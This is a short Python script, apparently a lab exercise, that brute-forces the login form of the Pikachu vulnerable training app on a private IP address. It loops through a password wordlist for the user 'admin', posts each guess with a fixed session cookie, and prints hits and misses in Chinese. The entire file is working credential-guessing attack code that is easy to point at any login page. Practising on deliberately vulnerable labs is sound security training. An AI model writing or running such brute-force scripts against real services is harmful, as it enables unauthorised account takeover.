import requests

# ===== 配置区 =====
TARGET_URL = "http://192.168.73.135/pikachu/vul/burteforce/bf_form.php"
COOKIE = "PHPSESSID=5hec33rjdbbjh4d6pbm10imae5; security=low"


def try_login(username, password):
    headers = {"Cookie": COOKIE}
    data = {"username": username, "password": password, "submit": "Login"}
    r = requests.post(TARGET_URL, data=data, headers=headers, timeout=5)
    return r


def main():
    username = "admin"
    with open("passwords.txt", "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    for i, pwd in enumerate(passwords, 1):
        r = try_login(username,pwd)
        if "login success" in r.text:
            print(f"[+]成功！用户名：{username}，密码：{pwd}")
            return
        else:
           print(f"[-]失败！{i}，密码：{pwd}")
    print("密码字典跑完，未找到")



if __name__ == "__main__":
    main()
